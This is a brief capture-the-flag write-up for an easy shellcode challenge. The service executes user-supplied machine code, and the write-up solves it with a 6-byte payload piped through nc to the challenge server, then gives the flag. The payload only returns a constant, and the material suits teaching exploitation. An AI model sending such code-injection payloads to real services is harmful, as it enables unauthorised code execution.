# Shellcode

**Category:** Pwn  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-07  
**Connection:** nc chals.tropicalhunters.com 9008  

## Challenge statement

The service executes up to 16 bytes of machine code that you send. Make that code return 0x1337.

## Status

Solved. Full technical write-up below.

## Analysis

The program allocates RWX memory with `mmap`, reads up to 16 bytes from the user into
it, executes it as a function (`call rax`), and checks that `eax == 0x1337`. There is no
protection at all; raw machine code sent by the user runs directly.

## Exploitation

`mov eax, 0x1337; ret` is only 6 bytes (`b8 37 13 00 00 c3`):

```bash
printf '\xb8\x37\x13\x00\x00\xc3' | nc chals.tropicalhunters.com 9008
```

## Flag

```
TH{yqKOECqoaUb0RvrUUl83xdlx}
```
